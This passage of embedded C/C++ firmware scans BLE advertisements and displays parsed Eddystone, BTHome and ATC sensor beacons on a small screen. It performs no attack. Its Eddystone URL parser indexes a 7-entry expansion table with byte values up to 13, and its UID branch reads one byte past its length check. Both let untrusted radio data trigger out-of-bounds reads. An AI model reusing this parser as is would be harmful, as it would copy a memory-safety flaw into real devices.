          else if (d[4] == 0x02) scheme = "http://";
          else if (d[4] == 0x03) scheme = "https://";
          while (*scheme && o + 1 < sizeof(url)) url[o++] = *scheme++;
          for (uint8_t k = 5; k < dlen && o + 1 < sizeof(url); k++) {
            uint8_t c = d[k];
            if (c >= 0x20 && c < 0x7F) url[o++] = (char)c;
            else if (c < 0x0E) {
              static const char* const EXP[] = {
                ".com/", ".org/", ".edu/", ".net/", ".info/",
                ".biz/", ".gov/"
              };
              const char* ex = EXP[c];
              while (*ex && o + 1 < sizeof(url)) url[o++] = *ex++;
            }
          }
          url[o] = '\0';
          snprintf(l1, sizeof(l1), "Eddy URL");
          snprintf(l2, sizeof(l2), "%.23s", url);
          beaconAdd(1, native, rssi, l1, l2);
        } else if (frame == 0x20 && dlen >= 8) {
          uint16_t mv = (uint16_t)((d[4] << 8) | d[5]);
          int16_t t8 = (int16_t)((d[6] << 8) | d[7]);
          snprintf(l1, sizeof(l1), "Eddy TLM");
          snprintf(l2, sizeof(l2), "%umV %.1fC", (unsigned)mv,
                   (double)t8 / 256.0);
          beaconAdd(1, native, rssi, l1, l2);
        } else if (frame == 0x00 && dlen >= 6) {
          snprintf(l1, sizeof(l1), "Eddy UID");
          snprintf(l2, sizeof(l2), "%02X%02X%02X%02X",
                   d[3], d[4], d[5], d[6]);
          beaconAdd(1, native, rssi, l1, l2);
        }
      }

      // --- BTHome v2: service data 0xFCD2 --------------------------------
      else if (type == 0x16 && dlen >= 5 && d[0] == 0xD2 && d[1] == 0xFC) {
        int16_t t100 = -9999;
        uint16_t h100 = 0xFFFF;
        int batt = -1;
        uint8_t k = 3;                       // d[2] = device info
        while (k + 1 < dlen) {
          uint8_t oid = d[k];
          if (oid == 0x00) { k += 2; }
          else if (oid == 0x01) { batt = d[k + 1]; k += 2; }
          else if (oid == 0x02 && k + 2 < dlen) {
            t100 = (int16_t)((uint16_t)d[k + 1] |
                             ((uint16_t)d[k + 2] << 8));
            k += 3;
          } else if (oid == 0x03 && k + 2 < dlen) {
            h100 = (uint16_t)((uint16_t)d[k + 1] |
                              ((uint16_t)d[k + 2] << 8));
            k += 3;
          } else {
            break;
          }
        }
        snprintf(l1, sizeof(l1), "BTHome T/H");
        if (t100 != -9999 && h100 != 0xFFFF)
          snprintf(l2, sizeof(l2), "%.1fC %.0f%% %d",
                   (double)t100 / 100.0, (double)h100 / 100.0, batt);
        else if (t100 != -9999)
          snprintf(l2, sizeof(l2), "%.1fC B:%d",
                   (double)t100 / 100.0, batt);
        else
          snprintf(l2, sizeof(l2), "B:%d", batt);
        beaconAdd(2, native, rssi, l1, l2);
      }

      // --- ATC / custom env sensor on 0x181A -----------------------------
      else if (type == 0x16 && dlen >= 8 && d[0] == 0x1A && d[1] == 0x18) {
        const uint8_t* q = d + 2;
        int16_t rawT = (int16_t)((uint16_t)q[0] | ((uint16_t)q[1] << 8));
        double temp = (double)rawT / 100.0;
        if (temp < -40.0 || temp > 85.0) temp = (double)rawT / 10.0;
        uint16_t rawH = (uint16_t)((uint16_t)q[2] | ((uint16_t)q[3] << 8));
        double hum = (double)rawH / 100.0;
        if (hum > 100.0) hum = (double)rawH / 10.0;
        int batt = (dlen >= 9) ? q[6] : -1;
        snprintf(l1, sizeof(l1), "ATC T/H");
        snprintf(l2, sizeof(l2), "%.1fC %.0f%% B:%d", temp, hum, batt);
        beaconAdd(2, native, rssi, l1, l2);
      }

      i = (uint8_t)(i + elen + 1);
    }
}

void BleBeaconCallbacks::onResult(BLEAdvertisedDevice dev) {
  const uint8_t* p = dev.getPayload();
  size_t len = dev.getPayloadLength();
  if (p == nullptr || len < 5) return;

  BLEAddress addr = dev.getAddress();
  uint8_t* native = (uint8_t*)addr.getNative();
  if (native == nullptr) return;
  beaconParsePayload(p, len, native, (int8_t)dev.getRSSI());
}

BleBeaconCallbacks bleBeaconCallbacks;

void bleBeaconStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_BLE_MENU, 1800);
    return;
  }

  bleBeaconReset();
  bleScanStartWith(&bleBeaconCallbacks);

  wtPhase = 1;
  uiDirty = true;
  Serial.println("BLE beacons: scanning");
}

void serviceBleBeacon() {
  if (wtPhase != 1) return;
  if ((uint32_t)(millis() - wtUiTick) >= 300) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void drawBleBeaconScreen() {
  beginFrame();
  drawHeader("BLE BEACONS");

  uint32_t total, ib, ed, se;
  uint8_t n, head;
  BeaconInfo newest[2];
  memset(newest, 0, sizeof(newest));

  portENTER_CRITICAL(&beaconMux);
  total = beaconTotal;
  ib = beaconIbeacon;
  ed = beaconEddy;
  se = beaconSensor;
  n = beaconCount;
  head = beaconHead;
  for (uint8_t k = 0; k < 2 && k < n; k++) {
    uint8_t idx = (uint8_t)((head + BEACON_MAX - 1 - k) % BEACON_MAX);
    newest[k] = beaconList[idx];
  }
  portEXIT_CRITICAL(&beaconMux);

  char line[28];
  snprintf(line, sizeof(line), "All %lu  iB%lu Ed%lu S%lu",
           (unsigned long)total, (unsigned long)ib, (unsigned long)ed,
           (unsigned long)se);
  display.setCursor(0, 10);
  display.print(line);

  if (n == 0) {
    display.setCursor(0, 26);
    display.print("Listening...");
    display.setCursor(0, 40);
    display.print("iB / Eddy / BTHome");
    printFooter("# clr *exit");
    return;
  }

  for (uint8_t k = 0; k < 2 && k < n; k++) {
    int16_t y = 20 + (int16_t)k * 18;
    display.setCursor(0, y);
    display.print(newest[k].line1);
    display.setCursor(0, y + 8);
    display.print(newest[k].line2);
  }

  printFooter("# clr *exit");
}

void handleBleBeaconKey(char key) {
  if (key == '#') {
    bleBeaconReset();
    uiDirty = true;
  }
}


